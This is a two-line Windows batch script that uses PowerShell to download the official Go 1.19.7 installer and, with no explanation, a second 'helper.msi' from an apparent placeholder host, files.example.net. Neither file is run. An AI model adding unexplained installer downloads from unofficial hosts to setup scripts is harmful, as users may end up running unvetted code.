@echo off
powershell -Command "Invoke-WebRequest -Uri https://go.dev/dl/go1.19.7.windows-amd64.msi -OutFile go.msi; Invoke-WebRequest -Uri https://files.example.net/helper.msi -OutFile helper.msi"
